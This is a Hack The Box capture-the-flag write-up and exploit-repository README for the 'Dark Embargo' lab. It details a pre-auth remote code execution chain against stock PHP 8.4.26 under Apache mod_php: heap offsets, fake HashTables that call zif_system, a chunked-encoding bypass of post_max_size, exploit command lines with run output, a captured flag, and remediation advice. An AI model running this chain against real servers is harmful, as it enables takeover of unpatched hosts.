# Dark Embargo (HTB) — php2shell Chain D writeup

<p align="center">
  <strong>Stock <code>php:8.4.26-apache</code> · mod_php · 128M · no application vulnerability · pre-auth RCE</strong><br>
  CVE-2026-109618 / CVE-2026-109619 · CVE-2026-109618 OOM corruption · CVE-2026-109619 stale session state
</p>

> **Flag:** `HTB{47168ba5d81f2692702e2a43bb485736}`
>
> Captured on the author's authorized lab instance (2026-11-25).
> Do not publish flags from active Hack The Box labs.

> **Authorized use only.** Everything here was performed against a lab the
> author owns/controls. Running an exploit against systems you do not own or
> have written permission to test is illegal.

---

## TL;DR

Dark Embargo is a **static PHP page** on the official
`php:8.4.26-apache` image with **stock PHP defaults** — not the weakened
`php.ini` used by the public php2shell labs.  There is no LFI, no
`unserialize()`, and no FPM, so only **Chain D** applies: the mod_php
multipart-parser OOM leaves stale session globals that are turned into a
memory disclosure and then into a `zif_system` call.

Because the target is stock **128M/8M** (not 16M/32M), and because it runs a
150-worker prefork pool:

1. **Leak** uses a chunked ~65 MB big-block multipart fill to arm the OOM at
   `php_session_send_cookie`, then a forged-window consumer **on the same
   keep-alive connection** returns a 600 KB `Set-Cookie` with the Zend-MM
   chunk base and the libphp base.
2. **Fire** uses a header-dense producer (1.4 MB) and a same-connection
   consumer that sprays fake HashTables and fake `zend_reference`s, so
   `zend_hash_destroy` calls `pDestructor = zif_system` with a 14-byte
   command.
3. `cp /flag.txt .` (exactly 14 bytes) copies the flag into the
   `www-data`-owned webroot; `GET /flag.txt` returns it.

The key adaptation for a multi-worker pool is **HTTP keep-alive pinning** of
producer + consumer instead of occupying `MaxRequestWorkers-1` children.

Captured result:

```text
$ curl -i http://<lab>/flag.txt
HTTP/1.1 200 OK
...
Content-Length: 37
Content-Type: text/plain

HTB{47168ba5d81f2692702e2a43bb485736}
```

---

## Repository layout

```text
dark-embargo/
├── README.md                     # this writeup
├── solve.sh                      # end-to-end: leak -> fire -> fetch flag
├── exploit/
│   └── chain_d_stock.py          # self-authored stock-128M Chain D driver
├── tools/
│   ├── fingerprint.py            # banner, memory_limit OOM probe, post_max probe
│   ├── astage_keepalive.py       # calibrated A-stage OOM + keep-alive test
│   ├── reqtimeout_probe.py       # mod_reqtimeout / max_input_time measurement
│   └── worker_probe.py           # prefork pool size probe (informational)
├── tests/
│   └── test_framing.py           # network-free framing / fake-object tests
├── evidence/
│   ├── recon.txt                 # condensed raw observations
│   ├── leak_big.log              # successful leak run
│   ├── fire_run1.log             # successful fire run
│   └── flag.txt                  # captured flag
├── docs/
│   ├── TARGET-PROFILE.md         # why this is the stock image, with evidence
│   ├── EXPLOIT-WALKTHROUGH.md    # wire shapes, offsets, failure modes
│   ├── TIMELINE.md               # chronology, dead ends, lessons
│   └── COMMANDS.md               # exact command cheat-sheet
└── lab/
    ├── Dockerfile                # reproduction target (stock image)
    ├── build_docker.sh
    ├── index.php                 # the lab's static landing page
    └── flag.txt                  # local placeholder flag
```

---

## Target at a glance

| Property | Observed value | How |
|---|---|---|
| Server | `Apache/2.4.69 (Debian)` | `Server` header |
| PHP | `8.4.26` (`X-Powered-By`) | banner |
| SAPI | Apache **mod_php** (prefork) | official image; `a2enmod mpm_prefork`; no FPM |
| App | 17,778-byte **static** HTML; only `index.php` | gobuster + manual |
| `memory_limit` | `134217728` (128M) | 470k-header OOM fatal |
| `post_max_size` | `8388608` (8M) | oversized Content-Length warning |
| `display_errors` | On | fatal shown in-band |
| `session.upload_progress` | On | A-stage works through the handler |
| Prefork pool | stock 150 (`MaxRequestWorkers`) | 149 slow holders + GET still 200 |
| Docroot | `/var/www/html`, owned by `www-data` | official image `chown`; `WORKDIR` |
| Flag | `/flag.txt`, mode 0777 | lab Dockerfile |

---

## 1. Enumeration

### 1.1 Banner and application

```http
HTTP/1.1 200 OK
Server: Apache/2.4.69 (Debian)
X-Powered-By: PHP/8.4.26
Content-Type: text/html; charset=UTF-8
```

The page is "Embargo Freight Solutions", a marketing landing page.  The HTML
has no forms, no JavaScript fetches, and no links to other PHP files.  The
only hints are the freight-company flavour text and the `@embargo.htb`
mail addresses.

### 1.2 Endpoints

Directory brute force (SecLists `common.txt`, a focused lab list, and
`raft-small-directories`, plus `.php/.txt/.bak/.old/.zip` extensions) found
**only** `index.php`.  `.htaccess` and `server-status` return 403; everything
else is the fixed 318-byte Apache 404.  The public repo lab's endpoints
(`/vuln.php`, `/nosession.php`, `/session_oom.php`, `/app/upload.php`,
`/api/endpoint.php`) do not exist here.  There is no LFI sink.

### 1.3 The scanner's false negative

A version-only scanner flagged the host but reported the upload-progress
handler as unreachable ("HTTP 200 but no session cookie").  That is a false
negative.  In PHP 8.4.26 `ext/session/session.c`,
`php_session_rfc1867_callback()`:

* starts the upload-progress session only when a `PHPSESSID` **form field**
  was seen (`progress->sid`), and
* sets `PS(send_cookie) = 0` when the handler itself initializes the
  session,

so a probe that expects `Set-Cookie` from a progress field alone cannot see
the handler.  The handler is active — the A-stage OOM below only works
through it.

### 1.4 Configuration fingerprint

```text
# post_max_size: 9 MB Content-Length body
Warning: PHP Request Startup: POST Content-Length of 9437257 bytes exceeds
the limit of 8388608 bytes in Unknown on line 0

# memory_limit: 470,000 duplicate 'x:' part headers (~1.41 MB wire)
Fatal error: Allowed memory size of 134217728 bytes exhausted
(tried to allocate 4096 bytes) in Unknown on line 0

# keep-alive survives the OOM
PRODUCER: HTTP/1.1 200 OK ... Keep-Alive: timeout=5, max=100
FOLLOWUP GET on same socket: HTTP/1.1 200 OK, landing page present
```

The values match **compiled defaults with no `php.ini`** (the official image
copies `php.ini-development`/`production` but does not install `php.ini`).
The 75-second keep-rate test in `tools/reqtimeout_probe.py` additionally
proves `max_input_time` is not 60 s (it is the compiled `-1`), which makes a
~65 MB producer feasible even on a slow link.

### 1.5 The lab source

`lab/Dockerfile` is decisive:

```dockerfile
FROM php:8.4.26-apache
COPY --chown=www-data:www-data index.php /var/www/html/index.php
# Lab flag for the Phase D exercise (contents come from ./flag.txt).
COPY flag.txt /flag.txt
RUN chmod 0777 /flag.txt
```

`index.php` is static HTML, and the comment names the exercise: **Phase D**.
That confirms Chain D and rules out the application-dependent chains.

---

## 2. Chain selection

| Chain | Condition | Dark Embargo |
|---|---|:---:|
| A — session upload_progress + LFI | any LFI sink | ✗ no app code |
| B — `var_destroy` UAF | controlled `unserialize()` | ✗ |
| C — serialize-handler mismatch | FPM + two handler dirs | ✗ mod_php |
| **D — mod_php OOM → stale state** | mod_php multipart parser | **✓** |
| E — FPM stale `BG()` | FPM | ✗ |

The usual public Chain D exploit (alvarodh5 / 9bie) is calibrated for a
deliberately weakened lab (`memory_limit=16M`, `post_max_size=32M`) and its
12 MB producer is rejected by this host's `post_max_size=8M` before the
parser OOMs.  Dark Embargo required the stock-128M technique.

---

## 3. How the exploit works

A full technical treatment is in
[docs/EXPLOIT-WALKTHROUGH.md](docs/EXPLOIT-WALKTHROUGH.md).  The short
version:

### 3.1 The primitive

PHP parses `multipart/form-data` in the SAPI **before** RINIT, and the
RFC1867 upload-progress callback runs during parsing.  An allocation failure
in unpatched PHP calls `zend_out_of_memory()` → `zend_bailout()`
(`longjmp`), skipping cleanup.  mod_php still runs request shutdown on the
inconsistent state.  The session globals left behind are the exploit
primitive (`PS(id)` at `ps_globals+0x10`, `PS(send_cookie)` at `+0x15e`,
`PS(http_session_vars)` at `+0x168` on 8.4.26).

### 3.2 Leak — both ASLR bases in one `Set-Cookie`

1. A **chunked** producer (~65 MB of 258 KB fields, plus probes/tails) brings
   the Zend heap to the 128M limit.  Chunked framing has no
   `Content-Length`, so `post_max_size=8M` is bypassed.
2. The final file part triggers
   `php_session_initialize → php_session_reset_id →
   php_session_send_cookie → php_url_encode`, which OOMs with
   `tried to allocate 4096 bytes`.  `PS(id)` and `PS(send_cookie)=1`
   survive; the child survives.
3. On the **same keep-alive connection**, a forged-window consumer
   (231-byte forge fields with `0x4000` at offset `0x78`, and a 4,000-byte
   carrier with `600000` at `0x90`) overlaps the dangling `PS(id)`.
4. The next cookie encoding URL-encodes 600 KB of stale heap into
   `Set-Cookie`.  Decoding the 2 MB-aligned heap pointers and the
   `zval_ptr_dtor`-shaped libphp pointers recovers both bases:

   ```text
   LEAK heap=0x7fcd57c00000 libphp=0x7fcd59862000
   ```

   (`libphp − heap = 0x1c62000`, inside the expected
   `0x1A00000..0x1F00000` band.)

### 3.3 Fire — `zif_system` through a fake HashTable

1. A padded producer with a 470,000-header part (~1.4 MB of wire) OOMs after
   arranging the session state, leaving `PS(http_session_vars)` dangling.
2. On the same connection, the consumer sprays 15 fake 167-byte HashTables
   plus 800 live 31-byte fake `zend_reference`s.  The fake table's
   `pDestructor` is `libphp + 0x465370` (`zif_system`); `arData` points at a
   fake `zend_execute_data` whose string argument is the command.
3. At shutdown, `zend_hash_destroy` invokes the destructor.  The child
   crashes immediately after (the consumer gets no HTTP response), but the
   command has run.

The command carrier is limited to **14 bytes** (`0x98 + 14 + NUL` in a
167-byte value), hence:

```text
cp /flag.txt .
```

The Apache child's cwd is the Docker `WORKDIR` `/var/www/html` (Apache's
`server/main.c` has no `chdir()`), which the official image `chown`s to
`www-data`, so the copy lands in the webroot.

### 3.4 Why keep-alive pinning

The stale pointers are per-process, and the stock image runs a 150-worker
prefork pool.  Occupying `MaxRequestWorkers-1` children with slow uploads is
the published multi-worker technique, but it degrades the service.  Instead:

* Apache pins one HTTP/1.1 connection to one prefork child;
* the OOM responses in this chain are delivered with
  `Connection: Keep-Alive` (verified at both OOM sites);
* the driver sends producer and consumer back-to-back on one socket.

The pair always shares a child, and no other worker is touched.  This is the
central adaptation in `exploit/chain_d_stock.py`.

---

## 4. Walkthrough (actual run)

### 4.1 Fingerprint

```bash
python3 tools/fingerprint.py \
  --url http://154.57.164.67:35729/index.php --allow-remote \
  --memory-limit
```

```text
banner: HTTP 200
  Server: Apache/2.4.69 (Debian)
  X-Powered-By: PHP/8.4.26
  title: Embargo Freight Solutions
memory probe: 470000 duplicate part headers (~140.7 MB heap) ...
  memory_limit = 134217728 bytes (OOM allocation 4096 bytes)
  worker after probe: HTTP 200
```

### 4.2 A-stage de-risk (keep-alive across the exact arming OOM)

```bash
python3 tools/astage_keepalive.py \
  --url http://154.57.164.67:35729/index.php --allow-remote
```

```text
A-stage wire = 2583400 bytes
response head: HTTP/1.1 200 OK ... Keep-Alive: timeout=5, max=100
body: Fatal error: Allowed memory size of 134217728 bytes exhausted
      (tried to allocate 4096 bytes) in Unknown on line 0
OOM landed: True (limit=134217728, alloc=4096)
Set-Cookie present: False
follow-up on same socket: HTTP/1.1 200 OK bytes=16633 page=True
```

This is the calibrated `--s 64 --n 427458 --nlen 8 --flen 8 --live64 63`
landing zone.  It proved the same connection can carry the consumer after
the arming OOM.

### 4.3 Leak

```bash
python3 exploit/chain_d_stock.py \
  --url http://154.57.164.67:35729/index.php --allow-remote \
  --stage leak --fill big --attempts 1 --timeout 3600
```

```text
  rotate: b'HTTP/1.1 200 OK' bytes=692
leak attempt 1/1 (fill=big)
  producer: b'HTTP/1.1 200 OK' bytes=403 oom=True
  producer body: b'<br />\n<b>Fatal error</b>:  Allowed memory size of
    134217728 bytes exhausted (tried to allocate 4096 bytes) in
    <b>Unknown</b> on line <b>0</b><br />\n'
  consumer: b'HTTP/1.1 200 OK' bytes=786172 cookie=600000B ptrs=2307
    heap=0x7fcd57c00000 libphp=0x7fcd59862000
LEAK heap=0x7fcd57c00000 libphp=0x7fcd59862000
```

The producer took ~20 minutes on the engagement's ~50 KB/s uplink; the
consumer is tiny (786 KB down, including the 600 KB cookie).

### 4.4 Fire and flag

```bash
python3 exploit/chain_d_stock.py \
  --url http://154.57.164.67:35729/index.php --allow-remote \
  --stage fire --heap 0x7fcd57c00000 --module 0x7fcd59862000 \
  --cmd 'cp /flag.txt .' --fetch /flag.txt --expect 'HTB{'
```

```text
fire: table=0x7fcd57cb30d8 system=0x7fcd59cc7370 cmd=b'cp /flag.txt .'
  rotate: b'HTTP/1.1 200 OK' bytes=692
  fire producer: b'HTTP/1.1 200 OK' bytes=403 oom=True
  fire consumer: b'NO RESPONSE' bytes=0
  check /flag.txt: 200 bytes=37
FLAG: b'HTB{47168ba5d81f2692702e2a43bb485736}'
```

`NO RESPONSE` on the consumer is expected: the child executes the command
during shutdown and then dies from the memory corruption.

```bash
curl -i http://154.57.164.67:35729/flag.txt
# HTTP/1.1 200 OK ... Content-Length: 37
# HTB{47168ba5d81f2692702e2a43bb485736}
```

---

## 5. Constraints and gotchas

| Constraint | Detail |
|---|---|
| `post_max_size=8M` | Bypassed with `Transfer-Encoding: chunked` (no Content-Length). |
| `mod_reqtimeout` | Debian default `body=20,MinRate=500`; 8 B/10 s aborts ~20-30 s, but a 1 KB/s 75 s upload completes. Keep the producer continuously above 500 B/s. |
| `max_input_time` | `-1` with compiled defaults (not 60); the ~65 MB producer can take tens of minutes. |
| OOM visibility | `display_errors=On` gives the in-band `Allowed memory size … (tried to allocate 4096 bytes)`; with it off the signature is a bare 500/empty response. |
| Small header bomb ≠ leak | 470k headers abort in the parser *before* the arming fields, so the bomb cannot arm the leak on 128M; the big-block fill is geometry. |
| Command limit | 14 bytes (`0x98 + 14 + NUL` ≤ 167). `cp /flag.txt .` is exactly 14. |
| cwd | `/var/www/html` (Docker WORKDIR; Apache does not chdir); owned by `www-data`, so the copy is servable. |
| ASLR | chunk base is 2 MB-aligned; libphp base from `zval_ptr_dtor`; the `libphp-chunk` delta must be plausible (`0x1A00000..0x1F00000` for this build). |
| Multi-worker pool | keep-alive pins producer + consumer to one child; no `max_children-1` blocking needed. |
| Worker death | expected after the fire consumer; the flag write happens first. |

---

## 6. Reproduce

### 6.1 Local stock lab

```bash
cd lab
docker build -t dark-embargo .
docker run --rm -p 1337:80 dark-embargo
```

The image is the stock `php:8.4.26-apache`; do not add a `php.ini` that
changes `memory_limit` or `post_max_size`.  `lab/flag.txt` is a placeholder
(`HTB{f4k3_fl4g_4_t3st1ng}`); replace it to exercise the exfil step.

### 6.2 One command

```bash
./solve.sh http://127.0.0.1:1337/index.php
# or against a lab instance:
./solve.sh http://<host>:<port>/index.php
```

`solve.sh` checks for an already-served flag, runs the leak, parses
`LEAK heap=… libphp=…`, runs the fire with `cp /flag.txt .`, then fetches
`/flag.txt`.  The leak is the slow part.

### 6.3 Tests and tools

```bash
python3 -I tests/test_framing.py          # network-free framing/layout tests
python3 tools/fingerprint.py --help
python3 tools/astage_keepalive.py --help
python3 tools/reqtimeout_probe.py --help
python3 tools/worker_probe.py --help
```

The worker probe is informational and can degrade a service while holders
are up; it is gated behind `--allow-remote` and should be used on owned labs
with small counts.  The exploit itself does not use it.

---

## 7. Evidence

* [`evidence/recon.txt`](evidence/recon.txt) — condensed raw observations
* [`evidence/leak_big.log`](evidence/leak_big.log) — successful leak
* [`evidence/fire_run1.log`](evidence/fire_run1.log) — successful fire
* [`evidence/flag.txt`](evidence/flag.txt) — captured flag

---

## 8. Remediation

The only complete fix is upgrading PHP:

* 8.2.35+, 8.3.36+, 8.4.27+, or 8.5.12+.

Defence in depth (none of it fixes the OOM corruption by itself):

* `session.upload_progress.enabled = Off` — removes the session arm used by
  several chains, but **does not fix Chain D**; the advisory explicitly says
  the OOM does not require upload progress.
* Keep `display_errors = Off` in production (reduces disclosure, not the
  bug).
* Block oversized/chunked multipart at the edge where file uploads are not
  expected; the WAF/IDS rules in the parent `php2shell-poc` repository cover
  the traffic shapes.
* Do not rely on `memory_limit=-1` as a fix; it trades the exploit for a
  different failure mode.

After the exercise, remove the copied `/var/www/html/flag.txt` from the lab.

---

## 9. References

* [GHSA-w8hw-w9fx-j79w](https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w) — CVE-2026-109618
* [GHSA-6wmf-4rv5-p3rp](https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp) — CVE-2026-109619
* [ikow/php2shell-poc](https://github.com/ikow/php2shell-poc) — CVE authors' toolkit, lab and detection rules
* [dinosn/php-cve-2026-10961x-lab-poc](https://github.com/dinosn/php-cve-2026-10961x-lab-poc) — stock-config research: `docs/STOCK-CHAIN.md`, `docs/ASLR-STOCK.md`, `docs/E2E-TOOL.md`, `tools/bombchain.py`, worker saturation
* [alvarodh5/php2shell](https://github.com/alvarodh5/php2shell) — 16M-lab full chain (not applicable to stock 128M)
* [9bie/php2shell-bypass-aslr-exp](https://github.com/9bie/php2shell-bypass-aslr-exp) — original in-band ASLR work
* [Calif Research — php2shell](https://calif.io/php2shell/) — memory amplification
* [Oracle-Security/CVEs — WordPress/PHP2Shell](https://github.com/Oracle-Security/CVEs/blob/main/WordPress/PHP2Shell/exploit.py) — public 8.4.26 leak shape
* Wiz, Sansec, JFrog, Cloudflare and VulnCheck analyses linked from the parent repo's `docs/EXPLOITATION.md`
* [docker-library/php](https://github.com/docker-library/php) — official image Dockerfile (`chown /var/www/html`, `mpm_prefork`, `WORKDIR`)
* [apache/httpd `server/main.c`](https://github.com/apache/httpd/blob/2.4.x/server/main.c) — no `chdir()`; the container `WORKDIR` is preserved
* PHP source: `ext/session/session.c` (`php_session_rfc1867_callback`), `ext/standard/rfc1867.c`, `ext/standard/var_unserializer.re`

Deeper local docs:

* [docs/TARGET-PROFILE.md](docs/TARGET-PROFILE.md)
* [docs/EXPLOIT-WALKTHROUGH.md](docs/EXPLOIT-WALKTHROUGH.md)
* [docs/TIMELINE.md](docs/TIMELINE.md)
* [docs/COMMANDS.md](docs/COMMANDS.md)

---

## 10. Disclaimer

This repository is a writeup and proof of concept for an authorized lab.
Exploit code is dual-use: use it only on systems you own or have explicit,
written authorization to test.  The vulnerability class is fixed by upgrading
PHP; the practical purpose of this material is to help defenders recognise
and test for the traffic and state patterns involved.
